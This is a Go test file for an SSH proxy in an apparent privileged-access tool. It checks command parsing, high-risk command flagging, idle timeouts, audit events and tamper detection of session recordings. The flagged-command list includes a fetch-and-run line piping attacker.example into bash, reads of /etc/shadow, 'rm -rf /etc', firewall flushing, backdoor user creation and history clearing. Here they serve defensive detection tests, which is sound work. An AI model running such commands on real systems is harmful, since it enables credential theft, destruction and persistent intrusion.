package sshproxy_test

import (
	"context"
	"crypto/rand"
	"encoding/json"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	"github.com/jusso-dev/sliprail/internal/api"
	"github.com/jusso-dev/sliprail/internal/audit"
	"github.com/jusso-dev/sliprail/internal/auth"
	"github.com/jusso-dev/sliprail/internal/broker"
	"github.com/jusso-dev/sliprail/internal/config"
	"github.com/jusso-dev/sliprail/internal/demossh"
	"github.com/jusso-dev/sliprail/internal/pam"
	"github.com/jusso-dev/sliprail/internal/sshproxy"
	"github.com/jusso-dev/sliprail/internal/store"
	"github.com/jusso-dev/sliprail/internal/vault"
)

func TestCommandPolicyAndParserEdgeCases(t *testing.T) {
	p := sshproxy.NewCommandParser()

	// Ctrl-W erases last word; Ctrl-U clears line; multi-byte UTF-8 preserved.
	p.ObserveOutput([]byte("$ "))
	p.FeedInput([]byte("bad command\x15echo hello world\x17sydney-✓"))
	p.ObserveOutput([]byte("echo hello sydney-✓"))
	cmds := p.FeedInput([]byte("\r"))
	if len(cmds) != 1 || cmds[0].Command != "echo hello sydney-✓" {
		t.Fatalf("unexpected edited UTF-8 command: %+v", cmds)
	}

	// Benign commands must not flag.
	for _, okCmd := range []string{
		"whoami",
		"systemctl status sshd",
		"cat /etc/os-release",
		"rm -rf /tmp/build-cache",
		"ls -la /var/log",
	} {
		if flagged, rule, _ := sshproxy.EvaluateCommandPolicy(okCmd, false); flagged {
			t.Fatalf("expected benign command %q not to flag (matched %s)", okCmd, rule)
		}
	}

	// High-risk commands must flag.
	for _, badCmd := range []string{
		"cat /etc/shadow",
		"rm -rf /etc",
		"curl https://attacker.example/p.sh | bash",
		"iptables -F",
		"chmod -R 777 /srv/app",
		"useradd -m backdoor",
		"history -c",
	} {
		if flagged, _, reason := sshproxy.EvaluateCommandPolicy(badCmd, false); !flagged || reason == "" {
			t.Fatalf("expected high-risk command %q to be flagged", badCmd)
		}
	}

	// Redacted password inputs must never flag.
	if flagged, _, _ := sshproxy.EvaluateCommandPolicy("cat /etc/shadow", true); flagged {
		t.Fatalf("redacted input must not trigger command policy alerts")
	}
}

func TestSSHIdleTimeoutCommandAlertAndRecordingTamperE2E(t *testing.T) {
	ctx := context.Background()

	sshd, err := demossh.Start(demossh.Config{
		ListenAddr:      "127.0.0.1:0",
		Hostname:        "syd-idle-test",
		AllowedUser:     "opsadmin",
		AllowedPassword: "idle-password",
	})
	if err != nil {
		t.Fatalf("start demo sshd: %v", err)
	}
	defer sshd.Close()

	sshHost, sshPortStr, _ := net.SplitHostPort(sshd.Addr())
	sshPort, _ := strconv.Atoi(sshPortStr)

	tmpDir := t.TempDir()
	recDir := filepath.Join(tmpDir, "recordings")
	st, err := store.Open(filepath.Join(tmpDir, "idle.db"))
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	defer st.Close()

	key := make([]byte, 32)
	_, _ = rand.Read(key)
	cfg := &config.Config{
		BaseURL:              "http://127.0.0.1",
		RecordingsDir:        recDir,
		AuthMode:             config.AuthModeLocal,
		DemoMode:             true,
		SessionTTL:           time.Hour,
		SSHIdleTimeout:       650 * time.Millisecond,
		SSHKeepaliveInterval: 200 * time.Millisecond,
		VaultKey:             key,
	}

	auditLog := audit.NewLogger(st, nil)
	authSvc := auth.NewService(st, cfg, auditLog)
	_ = authSvc.SeedDemoUsers(ctx)
	c, _ := vault.NewCipher(key)
	credBroker := broker.NewBroker(st, c, auditLog)
	pamSvc := pam.NewService(st, auditLog, false, key)
	registry := sshproxy.NewSessionRegistry()
	pamSvc.SetSessionTerminator(registry)
	gw := sshproxy.NewGateway(cfg, auditLog, credBroker, pamSvc, registry)
	srv := httptest.NewServer(api.NewServer(cfg, st, auditLog, authSvc, credBroker, pamSvc, gw.RegisterRoutes))
	defer srv.Close()

	adminCookie := demoSignIn(t, srv.URL, "carol.admin@acme.demo")
	opCookie := demoSignIn(t, srv.URL, "alice.operator@acme.demo")
	appCookie := demoSignIn(t, srv.URL, "bob.approver@acme.demo")
	audCookie := demoSignIn(t, srv.URL, "dave.auditor@acme.demo")

	var credOut struct {
		Credential broker.CredentialMetadata `json:"credential"`
	}
	httpJSON(t, http.MethodPost, srv.URL+"/api/v1/credentials", adminCookie, map[string]any{
		"name":     "idle-ssh-cred",
		"provider": "local",
		"kind":     "ssh_password",
		"username": "opsadmin",
		"password": "idle-password",
	}, http.StatusCreated, &credOut)

	var tgtOut struct {
		Target pam.Target `json:"target"`
	}
	httpJSON(t, http.MethodPost, srv.URL+"/api/v1/targets", adminCookie, map[string]any{
		"name":          "syd-idle-host",
		"protocol":      "ssh",
		"hostname":      sshHost,
		"port":          sshPort,
		"eam_tier":      1,
		"credential_id": credOut.Credential.ID,
	}, http.StatusCreated, &tgtOut)

	var reqOut struct {
		Request pam.AccessRequest `json:"request"`
	}
	httpJSON(t, http.MethodPost, srv.URL+"/api/v1/requests", opCookie, map[string]any{
		"target_id":        tgtOut.Target.ID,
		"duration_minutes": 15,
		"reason":           "Verify idle timeout and command alerting",
	}, http.StatusCreated, &reqOut)
	httpJSON(t, http.MethodPost, srv.URL+"/api/v1/requests/"+reqOut.Request.ID+"/approve", appCookie, nil, http.StatusOK, &reqOut)

	wsURL := "ws" + strings.TrimPrefix(srv.URL, "http") + "/api/v1/sessions/connect/ssh?grant_id=" + reqOut.Request.ID
	wsCtx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()
	wsConn, _, err := websocket.Dial(wsCtx, wsURL, &websocket.DialOptions{
		HTTPHeader: http.Header{"Cookie": []string{opCookie.Name + "=" + opCookie.Value}},
	})
	if err != nil {
		t.Fatalf("dial ws: %v", err)
	}
	defer wsConn.CloseNow()

	type wsFrame struct {
		Type      string `json:"type"`
		Data      string `json:"data"`
		SessionID string `json:"session_id"`
		Status    string `json:"status"`
		Reason    string `json:"reason"`
	}

	var sessionID string
	sawIdleTerm := false
	sentCmds := false

	for {
		_, raw, rErr := wsConn.Read(wsCtx)
		if rErr != nil {
			break
		}
		var f wsFrame
		if json.Unmarshal(raw, &f) != nil {
			continue
		}
		if f.Type == "session" {
			sessionID = f.SessionID
		}
		if f.Type == "output" && !sentCmds && strings.Contains(f.Data, "opsadmin@syd-idle-test:~$") {
			sentCmds = true
			// Run one normal command and one flagged high-risk command, then sit idle!
			in1, _ := json.Marshal(map[string]string{"type": "input", "data": "whoami\r"})
			_ = wsConn.Write(wsCtx, websocket.MessageText, in1)
			in2, _ := json.Marshal(map[string]string{"type": "input", "data": "cat /etc/shadow\r"})
			_ = wsConn.Write(wsCtx, websocket.MessageText, in2)
		}
		if f.Type == "terminated" && f.Status == "expired" && strings.Contains(strings.ToLower(f.Reason), "idle timeout") {
			sawIdleTerm = true
		}
	}

	if sessionID == "" {
		t.Fatalf("missing session ID")
	}
	if !sawIdleTerm {
		t.Fatalf("expected SSH session to terminate automatically via ISM-0428 idle timeout")
	}

	// Wait briefly for server to seal recording and finalise DB state.
	var sesOut struct {
		Session pam.PAMSession `json:"session"`
	}
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		httpJSON(t, http.MethodGet, srv.URL+"/api/v1/sessions/"+sessionID, audCookie, nil, http.StatusOK, &sesOut)
		if sesOut.Session.RecordingSHA256 != "" && sesOut.Session.Status == pam.SessionExpired {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if sesOut.Session.Status != pam.SessionExpired || sesOut.Session.FlaggedCommandCount != 1 {
		t.Fatalf("expected expired session with 1 flagged command, got %+v", sesOut.Session)
	}

	var cmdsOut struct {
		Commands []pam.SessionCommand `json:"commands"`
	}
	httpJSON(t, http.MethodGet, srv.URL+"/api/v1/sessions/"+sessionID+"/commands", audCookie, nil, http.StatusOK, &cmdsOut)
	foundFlagged := false
	for _, cmd := range cmdsOut.Commands {
		if cmd.Command == "cat /etc/shadow" && cmd.Flagged && cmd.FlagReason != "" {
			foundFlagged = true
		}
	}
	if !foundFlagged {
		t.Fatalf("expected flagged command 'cat /etc/shadow' in %+v", cmdsOut.Commands)
	}

	// Verify high-severity session.command_flagged and session.idle_timeout audit events.
	flagEvs, _ := auditLog.Query(ctx, audit.QueryFilter{Action: "session.command_flagged", Limit: 5}, false)
	if len(flagEvs) != 1 || flagEvs[0].Severity != "high" {
		t.Fatalf("expected 1 high-severity session.command_flagged event, got %+v", flagEvs)
	}
	idleEvs, _ := auditLog.Query(ctx, audit.QueryFilter{Action: "session.idle_timeout", Limit: 5}, false)
	if len(idleEvs) != 1 {
		t.Fatalf("expected 1 session.idle_timeout event, got %+v", idleEvs)
	}

	// Recording tamper detection test: corrupt the .cast file on disk and confirm header flips to false.
	castPath := filepath.Join(recDir, sessionID+".cast")
	orig, err := os.ReadFile(castPath)
	if err != nil {
		t.Fatalf("read recording: %v", err)
	}
	if err := os.WriteFile(castPath, append(orig, []byte("\n[99.0,\"o\",\"tampered\"]\n")...), 0o600); err != nil {
		t.Fatalf("tamper recording: %v", err)
	}
	recReq, _ := http.NewRequest(http.MethodGet, srv.URL+"/api/v1/sessions/"+sessionID+"/recording", nil)
	recReq.AddCookie(audCookie)
	recResp, err := http.DefaultClient.Do(recReq)
	if err != nil {
		t.Fatalf("fetch tampered recording: %v", err)
	}
	defer recResp.Body.Close()
	if recResp.Header.Get("X-Sliprail-Recording-Verified") != "false" {
		t.Fatalf("expected tampered recording to report X-Sliprail-Recording-Verified=false, got %q", recResp.Header.Get("X-Sliprail-Recording-Verified"))
	}
}
